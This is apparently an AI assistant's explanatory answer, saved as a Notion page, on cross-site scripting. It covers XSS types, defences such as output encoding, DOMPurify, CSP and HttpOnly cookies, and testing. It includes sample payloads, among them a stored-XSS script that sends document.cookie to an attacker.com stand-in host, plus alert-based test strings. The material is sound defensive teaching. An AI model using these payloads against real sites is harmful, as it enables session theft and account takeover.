---
notion_page_id: 3f5db6aa-17a8-812f-8a90-c265de337c31
---
What is XSS (Cross-Site Scripting)
Nice — XSS is a hugely important web-security topic. I’ll explain it simply and practically: what XSS is, types, how attacks work (examples), how to prevent and mitigate them (frontend + backend + headers), testing tips, and useful libraries. Ready? Let’s go.

---

# What is XSS (Cross-Site Scripting)?

**XSS** occurs when an attacker is able to inject malicious scripts into web pages viewed by other users. Those scripts run in the victim’s browser with the site’s privileges (cookies, DOM access, same-origin permissions).

---

# Types of XSS

1. **Stored (Persistent)**  
    Malicious script is stored on the server (e.g., in DB, comment, profile) and later served to other users.  
    → Very dangerous for high impact.
    
2. **Reflected (Non-persistent)**  
    Attack payload is reflected immediately in a response (e.g., in a search result or error page) when the user clicks a crafted link.  
    → Common in phishing.
    
3. **DOM-Based**  
    Client-side JavaScript reads attacker-controlled data (URL fragment, query, cookies) and writes it into the page unsafely (e.g., `innerHTML = location.hash`). No server vulnerability required.
    

---

# Simple attack examples

Reflected XSS example (URL):

```
https://example.com/search?q=<script>alert('XSS')</script>
```

If server outputs `q` value into page without escaping, script runs.

Stored XSS example:

- Attacker posts comment: `<script>fetch('https://attacker.com/?c='+document.cookie)</script>`
    
- Other users view the comment → script exfiltrates cookies.
    

DOM XSS example:

```js
// unsafe
document.getElementById('out').innerHTML = location.hash;
// attacker: https://site/#<img src=x onerror=alert(1)>
```

---

# Why XSS is dangerous

- Steal session cookies → account takeover (unless cookies HttpOnly)
    
- Forge requests / perform actions as user (CSRF-like)
    
- Keylogging, screen scraping, DOM manipulation
    
- Deliver ransomware, crypto-miners, phishing UI overlays
    

---

# Core principles of defense

1. **Never trust user input.**
    
2. **Escape / encode output** according to the context where it is inserted (HTML body, attribute, JavaScript, URL, CSS).
    
3. **Use a safe templating engine / framework** that auto-escapes by default.
    
4. **Use Content Security Policy (CSP)** as a strong mitigation layer.
    
5. **Use HttpOnly cookies** to reduce impact of cookie theft.
    
6. **Sanitize HTML when allowing safe markup** with a vetted sanitizer, never roll your own.
    

---

# Output encoding — rule of thumb

- **HTML body text** → HTML-encode (`<` → `&lt;`, `&` → `&amp;`, etc.)
    
- **HTML attribute** → Attribute-encode and quote attributes
    
- **JavaScript context** → JS string-encode (escape quotes, newlines)
    
- **URL context** → URL-encode
    
- **CSS context** → CSS-escape  
    Use OWASP ESAPI or framework helpers that handle context-aware encoding.
    

---

# Concrete prevention techniques

## Frontend frameworks (what they do)

- **React**: escapes values inside JSX by default. Avoid `dangerouslySetInnerHTML`.
    
- **Angular**: sanitizes and auto-escapes; `innerHTML` is sanitized; use `DomSanitizer.bypassSecurityTrust...` only if you absolutely trust the content (rare).
    
- **Vue**: double-curly `{{ }}` escapes; `v-html` inserts raw HTML — avoid unless sanitized.
    

## Use safe templates on server

- For Thymeleaf, JSP, Handlebars, etc., use the built-in escaping and do not disable it.
    

## Sanitize allowed HTML

If you must allow users to submit HTML (rich text), sanitize on server with a robust library:

- **Java**: OWASP Java HTML Sanitizer (recommended), jsoup with whitelist (but be cautious)
    
- **Node**: DOMPurify (client and server), sanitize-html  
    Example: DOMPurify in Node/Express
    

```js
const DOMPurify = require('dompurify')(new JSDOM('').window);
const clean = DOMPurify.sanitize(dirtyHtml);
```

## Content Security Policy (CSP)

Set a strict CSP to reduce impact:

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-...'; object-src 'none'; base-uri 'self';
```

CSP blocks inline scripts unless allowed via nonce/hash and blocks third-party script sources.

## Cookies

- `Set-Cookie: SESSION=...; HttpOnly; Secure; SameSite=Strict`
    
- HttpOnly prevents JavaScript from reading cookies (but XSS can still perform actions in-page).
    

## Avoid dangerous DOM APIs

- Avoid `innerHTML`, `outerHTML`, `document.write` with untrusted content.
    
- Prefer `textContent` / `innerText` for inserting text safely:
    

```js
el.textContent = userInput; // safe
```

## Use safe APIs for attributes

- Use `element.setAttribute('href', url)` with proper URL validation/encoding or use `URL` constructor to validate origin.
    

---

# Backend hardening practices

- Validate input shape/length even when not relied on for XSS prevention.
    
- HTML-encode output using context-aware libraries (OWASP Java Encoder for Java apps).
    
- Run security linters and automatic scans (Snyk, Sonar, etc.).
    
- Use CSP and other headers:
    
    - `X-Content-Type-Options: nosniff`
        
    - `X-Frame-Options: DENY` (clickjacking)
        
    - `Referrer-Policy`, `Strict-Transport-Security`, etc.
        

---

# Practical code snippets

### Safer DOM insertion (client)

```js
// Unsafe:
el.innerHTML = userInput;

// Safe:
el.textContent = userInput;
```

### Example: sanitize with OWASP Java HTML Sanitizer (Java)

```java
PolicyFactory policy = Sanitizers.FORMATTING.and(Sanitizers.LINKS);
String safe = policy.sanitize(dirtyHtml);
```

### Example: OWASP Java Encoder (encode for HTML)

```java
String safe = Encode.forHtml(userInput); // encodes <, >, &, "
```

---

# Testing for XSS

- Manual tests: inject payloads in inputs and URLs: `<script>alert(1)</script>`, `"><svg onload=alert(1)>`, `javascript:...` in href.
    
- Test stored and reflected endpoints.
    
- Use automated scanners: OWASP ZAP, Burp Suite, and browser extensions (DOM Invader).
    
- Use CSP reporting (`report-uri`) to learn attempted violations.
    

---

# Quick checklist for developers

-  Do not output unescaped user input into HTML, attributes, JS, CSS, or URLs.
    
-  Use framework/template auto-escaping; avoid raw HTML insertion.
    
-  Sanitize allowed HTML with vetted libraries (DOMPurify, OWASP sanitizer).
    
-  Add CSP headers and use nonces/hashes for allowed inline scripts if needed.
    
-  Set cookies `HttpOnly; Secure; SameSite`.
    
-  Review `v-html`, `dangerouslySetInnerHTML`, `innerHTML` usage — avoid them.
    
-  Test with ZAP/Burp and enable CSP reporting in staging.
    

---

# Example attack → prevention mapping

|Attack vector|Prevention|
|---|---|
|`<script>` in comment stored to DB|Sanitize on server or escape on output|
|URL param inserted into DOM|Use `textContent` or encode before insertion|
|Inline event attributes (`onclick`)|CSP disallow inline scripts; disallow `on*` attributes|
|`javascript:` links|Validate hrefs; block `javascript:` scheme|

---

# When XSS can't be fully prevented

If attackers may still inject script:

- Use CSP to block script execution from untrusted sources.
    
- Use HttpOnly cookies to prevent cookie theft via JS.
    
- Consider monitoring and incident response plans.
    

---

If you want, I can:

- give you a short **practical checklist** for a code review focused on XSS,
    
- or produce a **mini-demo project** (server + small frontend) that shows a stored XSS and then fixes it step-by-step using sanitization/CSP.
    

Which one would help you most?